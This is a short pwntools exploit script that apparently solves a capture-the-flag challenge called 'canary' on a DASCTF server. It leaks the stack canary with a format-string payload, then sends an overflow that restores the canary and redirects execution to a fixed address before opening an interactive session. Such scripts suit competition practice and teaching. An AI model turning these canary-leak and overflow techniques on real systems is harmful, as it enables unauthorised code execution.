

```python
from pwn import *

context(arch='amd64',os='linux',log_level='debug')
# p = process('./canary')
p=remote("9f2bd33384ce869cf61bd4f6.tcp-ctf2.dasctf.com", 9999, ssl=True)
e=ELF('./canary')

p.recvuntil(b'Give me some gift?\n')
payload=b'AAAAAAAA'+b'%11$p'
p.sendline(payload)
p.recvuntil(b'Oh thanks,There is my gift:')
print(p.recvuntil(b'AAAAAAAA'))
leak=int(p.recvuntil(b'S')[:-2],16)
print(hex(leak))
payload=cyclic(0x30-0x8)+p64(leak)+p64(0)+p64(0x401262)
p.sendline(payload)

p.interactive()

```